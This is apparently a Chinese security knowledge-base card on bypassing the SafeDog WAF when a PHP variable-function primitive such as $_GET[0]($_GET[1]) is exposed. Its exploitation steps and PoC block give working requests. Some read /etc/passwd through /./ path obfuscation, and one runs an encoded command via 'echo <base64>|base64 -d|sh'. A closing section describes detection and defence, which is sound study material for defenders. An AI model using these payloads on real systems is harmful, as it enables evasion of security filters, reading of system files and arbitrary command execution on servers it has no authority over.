---
id: web-php-rce-safedog-content-filter-path-obfuscation-base64-pipe
title: 已控危险函数时绕过安全狗内容检测：/./ 路径混淆读敏感文件与 base64 管道编码执行敏感命令
type: scenario
domain: web
path: web/php/rce
technique: safedog-content-filter-path-obfuscation-base64-pipe-bypass
tags:
- php
- safedog
- waf-bypass
- file-read
- command-execution
- base64
- path-obfuscation
- rce
cve: []
severity: medium
confidence: high
affected_versions: 安全狗 Linux 64 位 2.8.21207（原文实测版本）
status: verified
created: '2026-11-21'
updated: '2026-11-22'
verification:
  verified_by: verifier-V999
  verified_at: '2026-11-22T00:09:02+08:00'
  notes: 已对照原文核对：$_GET[0]($_GET[1]) 原语、file:///etc/passwd 被拦与 /./etc/./passwd 绕过、cat /etc/passwd 被拦与路径混淆绕过、echo base64|base64 -d|sh 编码执行均与原文及抽样图（02/05/08/10）一致；无 CVE；affected_versions 2.8.21207 见原文截图包名 safedog_an_linux64_2.8.21207，属原文实测版本，保留；无 sources/URL。skipped 的 SQLi 与 filename 换行上传场景经核对分别由既有 verified 卡覆盖（机制同族），不标 needs_extraction。未复跑 PoC；21 张图中抽样 4 张，其余策略性未读
url: /docs/web/php/rce/web-php-rce-safedog-content-filter-path-obfuscation-base64-pipe/
draft: false
kb_aliases:
- 安全狗命令执行绕过
- 安全狗文件读取绕过
- /./ 路径绕过 WAF
- 绝对路径加相对路径绕过
- base64 管道绕过 WAF
- echo base64 -d | sh
- 敏感命令检测绕过
---

## 一句话结论

当站点已经存在可控的危险函数原语（如 PHP 变量函数 `$_GET[0]($_GET[1])` 可调 `readfile`/`system`），但前置的安全狗按参数内容黑名单拦截 `file:///etc/passwd`、`cat /etc/passwd` 这类敏感字符串时，可在路径中插入冗余的 `/./` 段（`/./etc/./passwd`）让文件系统归一化后仍指向同一文件、而 WAF 的字面匹配失配；命令执行还可把整条敏感命令 base64 编码后用 `echo <b64>|base64 -d|sh` 交给 shell 解码执行，请求里不再出现任何敏感关键字。

## 原理

- 安全狗这类软 WAF 对 URL 参数做的是**字符串/正则黑名单匹配**：看到 `file://` 伪协议、`/etc/passwd` 路径、`cat /etc/passwd` 命令组合即拦截，并不理解路径与 shell 语义。
- 路径等价替换：`/etc/passwd` 与 `/./etc/./passwd` 在 POSIX 路径解析中指向同一个文件（`.` 表示当前目录，多余的路径段被内核归一化），但两者字符串不同，WAF 的敏感路径正则匹配不到后者；同一思路也适用于 `cat /./etc/./passwd`。
- 编码替换：`echo Y2F0IC9ldGMvcGFzc3dkCg==|base64 -d|sh` 在 shell 侧解码出 `cat /etc/passwd` 再执行；WAF 看到的只是 base64 串与 `base64 -d|sh`，不含 `cat`/`passwd` 等关键字（`base64 -d` 与 `sh` 本身不在其黑名单里）。
- 两种手法都利用了「检测时看到的表示」与「执行时解释的表示」不一致：前者是路径归一化差异，后者是编码层差异。
- 前提是危险函数原语本身未被禁用；安全狗对普通命令（如 `id`）往往并不拦截，只有涉及敏感信息/敏感命令时才触发规则，因此该绕过针对的是内容检测而非函数调用本身。

## 触发条件

- 站点已存在可调用的危险函数/命令执行原语（PHP 变量函数、一句话木马、命令注入点等）；
- 前置安全狗类 WAF（原文实测 Linux 64 位 2.8.21207），且未做语义/归一化检测；
- 目标为 Linux（`/./` 归一化与 `base64` 命令可用）；
- 攻击者可直接控制参数内容，不受前端限制。

## 利用步骤

1. 确认原语：如下载/读取函数可控，先发 `?0=readfile&1=file:///etc/passwd`，观察是否被安全狗拦截页拦截（原文被拦）。
2. 文件读取绕过：把路径改为 `/./etc/./passwd`（`?0=readfile&1=/./etc/./passwd`），WAF 放行且目标读到 `/etc/passwd`。
3. 命令执行探测：`?0=system&1=id` 通常不被拦截；`?0=system&1=cat /etc/passwd` 被拦。
4. 命令执行绕过一（路径混淆）：`?0=system&1=cat /./etc/./passwd`。
5. 命令执行绕过二（编码）：本地 `echo "cat /etc/passwd"|base64` 得到 `Y2F0IC9ldGMvcGFzc3dkCg==`，请求 `?0=system&1=echo%20Y2F0IC9ldGMvcGFzc3dkCg==|base64%20-d%20|sh`，shell 解码执行并回显文件内容。
6. 变体：其他敏感命令同样可先 base64 编码再管道解码；路径混淆可与其他无意义段拼接组合。

## PoC

```text
# 被拦：file:// 伪协议读文件 / 敏感命令
?0=readfile&1=file:///etc/passwd
?0=system&1=cat /etc/passwd

# 绕过 1：路径 /./ 混淆
?0=readfile&1=/./etc/./passwd
?0=system&1=cat /./etc/./passwd

# 绕过 2：base64 管道编码执行（echo "cat /etc/passwd"|base64 的结果）
?0=system&1=echo%20Y2F0IC9ldGMvcGFzc3dkCg==|base64%20-d%20|sh
```

说明：原文以 `$_GET[0]($_GET[1])` 测试文件为原语、安全狗 Linux 2.8.21207 为防护，截图验证了被拦与绕过两种结果；本卡未复跑。

## 变体与关联

- 同类「表示层不一致」绕过：MySQL 版本注释/内联注释绕过安全狗 SQLi（见 [[web-generic-sqli-safedog-inline-comment-newline-info-schema]] 等）、上传 filename 换行解析差异（见 [[web-generic-file-upload-filename-newline-chunked-suffix-waf-bypass]]）。
- 若 WAF 对参数做 URL 解码后再检测，可叠加多重 URL 编码；若对响应内容也做检测，需进一步做回显编码或外带。
- 关联 PHP 命令执行/回调原语：web/php/rce 目录下回调、禁用函数绕过类卡片。

## 检测与防御

- WAF 侧：对路径/命令参数做解码、归一化（折叠 `/.`、`//`、`/../`）后再匹配；对参数中出现的 base64 串（尤其与 `base64 -d`、`sh`、`eval` 同现）提高风险评分；命令执行检测不要只依赖子串黑名单。
- 应用侧：避免把用户输入当函数名/命令使用（变量函数、`system`/`readfile` 直接拼接）；禁用危险函数、限制 open_basedir。
- 检测：日志中检索 `base64 -d`、`|sh`、`/./` 与敏感路径组合、`?0=readfile` 类参数名；结合 WAF 拦截日志与源站访问日志比对被拦与放行请求。
